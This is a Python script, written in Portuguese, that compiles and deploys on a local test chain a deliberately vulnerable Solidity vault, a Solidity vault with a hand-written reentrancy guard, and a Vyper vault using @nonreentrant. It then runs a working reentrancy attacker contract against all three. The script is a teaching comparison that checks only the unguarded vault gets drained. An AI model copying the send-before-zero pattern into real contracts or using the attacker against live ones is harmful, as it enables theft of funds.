#!/usr/bin/env python3
"""reentrancia.py — o atacante que drena o Solidity sem guarda e falha no Vyper.

    python3 python/reentrancia.py

## O que este arquivo mostra, e por que ele é o centro do projeto

Os dois cofres do `CONTRATO.md` não movem ETH — são aritmética pura, e as duas
linguagens concordam neles em tudo. **Esta é a parte onde elas não concordam**,
e a diferença não é de aritmética: é de o que a linguagem **deixa esquecer**.

O padrão é o mais conhecido da história da EVM:

1. o cofre envia o valor ao sacador **antes** de zerar o saldo dele;
2. o envio transfere controle para o contrato do sacador;
3. ele chama `sacar` de novo, e o saldo ainda não foi zerado;
4. repete até drenar.

É o que esvaziou a DAO em 2016.

## A diferença entre as duas linguagens

* **Vyper tem `@nonreentrant` na linguagem.** Uma decoração, uma linha. O
  compilador gera o guarda.
* **Solidity não tem.** A proteção é um `modifier` escrito à mão, ou a ordem
  correta das operações. As duas funcionam — e **as duas podem ser
  esquecidas**.

Este arquivo implanta **três** cofres:

| cofre | proteção | o atacante |
|---|---|---|
| Solidity **sem** guarda | nenhuma | **drena** |
| Solidity **com** guarda | `modifier` à mão | falha |
| Vyper | `@nonreentrant` | falha |

E o ponto que o README faz com isso: **o Solidity com guarda é tão seguro
quanto o Vyper.** A diferença medível não é de segurança da linguagem — é de
quantas linhas separam o código correto do código explorável. Aqui são três
linhas de `modifier` contra uma decoração.
"""
from __future__ import annotations

import sys

SOLC = "0.8.28"

# ---------------------------------------------------------------- os cofres

COFRE_SOL_SEM_GUARDA = """// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

contract CofreVulneravel {
    mapping(address => uint256) public saldo;

    function depositar() external payable {
        saldo[msg.sender] += msg.value;
    }

    // A ordem ERRADA, e é só isso: envia antes de zerar.
    //
    // O `call` transfere controle ao destinatário, e nesse instante
    // `saldo[msg.sender]` ainda vale o valor cheio. Reentrar aqui passa pelo
    // `require` de novo.
    function sacar() external {
        uint256 v = saldo[msg.sender];
        require(v > 0, "sem saldo");
        (bool ok, ) = msg.sender.call{value: v}("");
        require(ok, "falha no envio");
        saldo[msg.sender] = 0;
    }

    function total() external view returns (uint256) {
        return address(this).balance;
    }
}
"""

COFRE_SOL_COM_GUARDA = """// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

contract CofreProtegido {
    mapping(address => uint256) public saldo;

    // O guarda, escrito à mão. São estas três linhas que o Vyper gera a partir
    // de uma decoração.
    uint256 private _travado;
    modifier naoReentrante() {
        require(_travado == 0, "reentrancia");
        _travado = 1;
        _;
        _travado = 0;
    }

    function depositar() external payable {
        saldo[msg.sender] += msg.value;
    }

    function sacar() external naoReentrante {
        uint256 v = saldo[msg.sender];
        require(v > 0, "sem saldo");
        (bool ok, ) = msg.sender.call{value: v}("");
        require(ok, "falha no envio");
        saldo[msg.sender] = 0;
    }

    function total() external view returns (uint256) {
        return address(this).balance;
    }
}
"""

# E o Vyper, com a MESMA ordem errada de propósito.
#
# O ponto é que a ordem errada não basta para ser explorável aqui: a decoração
# `@nonreentrant` faz o compilador gerar o guarda, e a segunda entrada reverte
# antes de chegar à lógica.
COFRE_VYPER = """# pragma version ~=0.4.0

saldo: public(HashMap[address, uint256])


@external
@payable
def depositar():
    self.saldo[msg.sender] += msg.value


@external
@nonreentrant
def sacar():
    v: uint256 = self.saldo[msg.sender]
    assert v > 0, "sem saldo"
    # A MESMA ordem errada do Solidity vulnerável: envia antes de zerar.
    raw_call(msg.sender, b"", value=v)
    self.saldo[msg.sender] = 0


@external
@view
def total() -> uint256:
    return self.balance
"""

# ---------------------------------------------------------------- o atacante
#
# Um contrato que deposita uma vez e, a cada recebimento, tenta sacar de novo.
#
# O limite de profundidade existe para o teste terminar: sem ele, o ataque
# recursionaria até o gás acabar, e o resultado seria "ficou sem gás" em vez de
# "drenou" — dois resultados diferentes que pareceriam o mesmo.
ATACANTE = """// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

interface ICofre {
    function depositar() external payable;
    function sacar() external;
}

contract Atacante {
    ICofre public alvo;
    uint256 public reentradas;
    uint256 public limite;

    constructor(address _alvo, uint256 _limite) {
        alvo = ICofre(_alvo);
        limite = _limite;
    }

    function atacar() external payable {
        alvo.depositar{value: msg.value}();
        alvo.sacar();
    }

    // O gancho: chamado a cada ETH recebido.
    receive() external payable {
        if (reentradas < limite) {
            reentradas += 1;
            // `try` para que uma reversão do cofre protegido NÃO derrube o
            // ataque inteiro -- sem isso, o cofre com guarda faria o
            // `atacar()` reverter, e o teste não distinguiria "o guarda
            // funcionou" de "o ataque quebrou por outro motivo".
            try alvo.sacar() {
            } catch {
            }
        }
    }

    function sacado() external view returns (uint256) {
        return address(this).balance;
    }
}
"""


def compila_sol(fonte: str, nome: str) -> dict:
    import solcx
    saida = solcx.compile_source(fonte, output_values=["abi", "bin"],
                                 solc_version=SOLC, optimize=False)
    chave = next(k for k in saida if k.endswith(":" + nome))
    return {"bytecode": saida[chave]["bin"], "abi": saida[chave]["abi"]}


def compila_vy(fonte: str) -> dict:
    import vyper
    saida = vyper.compile_code(fonte, output_formats=["bytecode", "abi"])
    b = saida["bytecode"]
    return {"bytecode": b[2:] if b.startswith("0x") else b, "abi": saida["abi"]}


def implanta(boa, dados: dict, *args):
    import json
    bc = bytes.fromhex(dados["bytecode"])
    if args:
        # O construtor do atacante recebe argumentos, que vão CONCATENADOS ao
        # bytecode de deploy -- é como a EVM os passa, e o `deploy_code` do
        # titanoboa não os codifica sozinho.
        from eth_abi import encode
        bc = bc + encode(["address", "uint256"], list(args))
    endereco, _ = boa.env.deploy_code(bytecode=bc)
    return boa.loads_abi(json.dumps(dados["abi"])).at(endereco)


def tenta_ataque(boa, cofre_dados, eh_vyper: bool, atacante_dados,
                 rotulo: str) -> tuple[int, int]:
    """Implanta o cofre, deposita uma isca, ataca, e devolve (reentradas, drenado)."""
    cofre = implanta(boa, cofre_dados)

    # A isca: outra conta deposita 3 ETH. É o que o atacante pode drenar além
    # do próprio depósito — sem isca, "drenar" e "sacar o que depositei" dariam
    # o mesmo número.
    isca = boa.env.generate_address()
    boa.env.set_balance(isca, 10 * 10 ** 18)
    with boa.env.prank(isca):
        cofre.depositar(value=3 * 10 ** 18)

    atacante = implanta(boa, atacante_dados, cofre.address, 5)

    dono = boa.env.generate_address()
    boa.env.set_balance(dono, 10 * 10 ** 18)
    with boa.env.prank(dono):
        try:
            atacante.atacar(value=1 * 10 ** 18)
        except Exception as e:
            print(f"  {rotulo}: o ataque reverteu inteiro "
                  f"({type(e).__name__})")

    reentradas = atacante.reentradas()
    saldo_atacante = boa.env.get_balance(atacante.address)
    # O que ele drenou ALÉM do próprio depósito de 1 ETH.
    drenado = saldo_atacante - 1 * 10 ** 18
    return reentradas, drenado


def main() -> int:
    import boa

    print()
    print("reentrância: o mesmo atacante contra três cofres")

    try:
        d_vuln = compila_sol(COFRE_SOL_SEM_GUARDA, "CofreVulneravel")
        d_prot = compila_sol(COFRE_SOL_COM_GUARDA, "CofreProtegido")
        d_atac = compila_sol(ATACANTE, "Atacante")
        d_vyper = compila_vy(COFRE_VYPER)
    except Exception as e:
        print(f"  ERRO ao compilar: {type(e).__name__}: {e}")
        return 1

    falhas = 0
    resultados = {}

    for rotulo, dados, eh_vy in (
        ("solidity SEM guarda", d_vuln, False),
        ("solidity COM guarda", d_prot, False),
        ("vyper @nonreentrant", d_vyper, True),
    ):
        r, drenado = tenta_ataque(boa, dados, eh_vy, d_atac, rotulo)
        resultados[rotulo] = (r, drenado)
        eth = drenado / 10 ** 18
        print(f"  {rotulo:<22} reentradas={r}  drenado além do depósito="
              f"{eth:+.2f} ETH")

    print()

    # As asserções. Cada uma é uma PREVISÃO, e falhar aqui significa que a
    # afirmação do README ficou obsoleta.
    r_vuln, d_v = resultados["solidity SEM guarda"]
    if d_v > 0:
        print(f"  ok     o cofre sem guarda FOI drenado "
              f"({d_v / 10 ** 18:.2f} ETH que não eram do atacante)")
    else:
        print("  FALHA  o cofre sem guarda NÃO foi drenado: o ataque não")
        print("         funciona, e a comparação não mede nada")
        falhas += 1

    r_prot, d_p = resultados["solidity COM guarda"]
    if d_p <= 0:
        print("  ok     o `modifier` escrito à mão impediu a drenagem")
    else:
        print(f"  FALHA  o cofre COM guarda foi drenado ({d_p}): o guarda")
        print("         não funciona, e o README afirma que funciona")
        falhas += 1

    r_vy, d_vy = resultados["vyper @nonreentrant"]
    if d_vy <= 0:
        print("  ok     o `@nonreentrant` do Vyper impediu a drenagem,")
        print("         com a MESMA ordem errada de operações no corpo")
    else:
        print(f"  FALHA  o cofre Vyper foi drenado ({d_vy}): a decoração")
        print("         não protegeu, e o CONTRATO.md afirma que protege")
        falhas += 1

    print()
    if falhas == 0:
        print("  As três previsões se confirmaram. E a conclusão honesta:")
        print("  o Solidity COM guarda é tão seguro quanto o Vyper — a")
        print("  diferença medível é que são três linhas de `modifier`")
        print("  contra uma decoração, e três linhas podem ser esquecidas.")
    else:
        print(f"  {falhas} previsão(ões) não se confirmaram.")
    print()
    return 1 if falhas else 0


if __name__ == "__main__":
    raise SystemExit(main())
